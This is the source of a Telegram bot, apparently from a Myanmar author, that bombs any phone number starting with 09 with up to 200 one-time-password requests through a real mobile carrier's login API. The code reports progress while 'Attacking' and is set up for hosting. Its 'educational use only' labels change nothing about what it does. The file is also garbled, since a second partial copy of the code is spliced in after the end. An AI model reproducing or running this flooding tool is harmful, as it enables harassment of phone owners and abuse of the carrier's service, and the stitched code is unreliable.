const { Telegraf, Scenes, session } = require('telegraf');
const axios = require('axios');
const express = require('express');

// ---------- CONFIG ----------
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
if (!BOT_TOKEN) throw new Error('TELEGRAM_BOT_TOKEN missing');

const bot = new Telegraf(BOT_TOKEN);

// ---------- OTP Attack Function ----------
async function sendOtpAttack(ctx, phone, count) {
    if (!phone.match(/^09\d{9}$/)) {
        await ctx.reply('❌ Invalid number. Must be 11 digits starting with 09.');
        return false;
    }

    const url = `https://apis.mytel.com.mm/myid/authen/v1.0/login/method/otp/get-otp?phoneNumber=${phone}`;
    let success = 0;
    const statusMsg = await ctx.reply(`🚀 Attacking ${phone}\nAttempts: 0/${count}`);

    for (let i = 1; i <= count; i++) {
        try {
            const res = await axios.get(url, { timeout: 4000 });
            if (res.status === 200) success++;
        } catch (err) {
            // ignore errors
        }
        if (i % 5 === 0 || i === count) {
            await ctx.telegram.editMessageText(
                ctx.chat.id,
                statusMsg.message_id,
                null,
                `🚀 Attacking ${phone}\nAttempts: ${i}/${count}\nSuccessful: ${success}`
            );
        }
    }

    await ctx.telegram.editMessageText(
        ctx.chat.id,
        statusMsg.message_id,
        null,
        `✅ Finished.\nTarget: ${phone}\nTotal: ${count}\nSuccess: ${success}\n⚠️ Educational only.`
    );
    return true;
}

// ---------- Scene Definition (Wizard) ----------
const phoneScene = new Scenes.WizardScene(
    'phoneScene',
    async (ctx) => {
        await ctx.reply('📞 Send phone number (11 digits, starts with 09):');
        return ctx.wizard.next();
    },
    async (ctx) => {
        const phone = ctx.message.text.trim();
        if (!phone.match(/^09\d{9}$/)) {
            await ctx.reply('❌ Invalid format. Try again or /cancel');
            return;
        }
        ctx.wizard.state.phone = phone;
        await ctx.reply('🔢 How many OTP requests? (1-200):');
        return ctx.wizard.next();
    },
    async (ctx) => {
        const count = parseInt(ctx.message.text);
        if (isNaN(count) || count < 1 || count > 200) {
            await ctx.reply('Enter a number between 1 and 200.');
            return;
        }
        const phone = ctx.wizard.state.phone;
        await ctx.reply(`⏳ Starting ${count} attempts on ${phone}...`);
        await sendOtpAttack(ctx, phone, count);
        return ctx.scene.leave();
    }
);

// ---------- Bot Handlers ----------
bot.start((ctx) => {
    ctx.reply(
        '👋 OTP Tester Bot\n/attack - Start OTP sequence\n' +
        '👨‍💻 @Ace_TM0 | Myanmar Cyber Security\n\n' +
        '⚠️ Educational use only.'
    );
});

// Command to enter the scene
bot.command('attack', (ctx) => ctx.scene.enter('phoneScene'));

// Cancel command to leave scene
bot.command('cancel', (ctx) => {
    ctx.scene.leave();
    ctx.reply('Cancelled.');
});

// Optional: fallback for any text while in scene is handled automatically

// ---------- Session & Stage Setup (CRITICAL!) ----------
const stage = new Scenes.Stage([phoneScene]);
bot.use(session());          // MUST come before stage
bot.use(stage.middleware()); // MUST come after session

// ---------- HTTP Keep‑Alive Server (for Render) ----------
const app = express();
const PORT = process.env.PORT || 10000;

app.get('/', (req, res) => res.send('Bot is running'));
app.listen(PORT, () => console.log(`HTTP server on port ${PORT}`));

// ---------- Launch Bot ----------
bot.launch()
    .then(() => console.log('✅ Bot started successfully'))
    .catch(err => console.error('❌ Bot launch error:', err));

// Graceful stop
process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));        }
    }

    await ctx.telegram.editMessageText(
        ctx.chat.id,
        statusMsg.message_id,
        null,
        `✅ Finished.\nTarget: ${phone}\nTotal: ${count}\nSuccess: ${success}\n⚠️ Educational only.`
    );
    return true;
}

// ---------- Conversation Wizard (Scene) ----------
const phoneScene = new Scenes.WizardScene(
    'phoneScene',
    async (ctx) => {
        await ctx.reply('📞 Send phone number (11 digits, starts with 09):');
        return ctx.wizard.next();
    },
    async (ctx) => {
        const phone = ctx.message.text.trim();
        if (!phone.match(/^09\d{9}$/)) {
            await ctx.reply('❌ Invalid format. Try again or /cancel');
            return;
        }
        ctx.wizard.state.phone = phone;
        await ctx.reply('🔢 How many OTP requests? (1-200):');
        return ctx.wizard.next();
    },
    async (ctx) => {
        const count = parseInt(ctx.message.text);
        if (isNaN(count) || count < 1 || count > 200) {
            await ctx.reply('Enter a number between 1 and 200.');
            return;
        }
        const phone = ctx.wizard.state.phone;
        await ctx.reply(`⏳ Starting ${count} attempts on ${phone}...`);
        await sendOtpAttack(ctx, phone, count);
        return ctx.scene.leave();
    }
);

// ---------- Bot Handlers ----------
bot.start((ctx) => {
    ctx.reply(
        '👋 OTP Tester Bot\n/attack - Start OTP sequence\n' +
        '👨‍💻 @Ace_TM0 | Myanmar Cyber Security'
    );
});

bot.command('attack', (ctx) => ctx.scene.enter('phoneScene'));
bot.command('cancel', (ctx) => {
    ctx.scene.leave();
    ctx.reply('Cancelled.');
});

// Register scene and session
const stage = new Scenes.Stage([phoneScene]);
bot.use(session());
bot.use(stage.middleware());

// ---------- HTTP Keep‑Alive Server (for Render) ----------
const app = express();
const PORT = process.env.PORT || 10000;

app.get('/', (req, res) => res.send('Bot is running'));
app.listen(PORT, () => console.log(`HTTP server on port ${PORT}`));

// ---------- Start Bot ----------
bot.launch()
    .then(() => console.log('Bot started'))
    .catch(err => console.error('Bot error:', err));

// Graceful stop
process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));
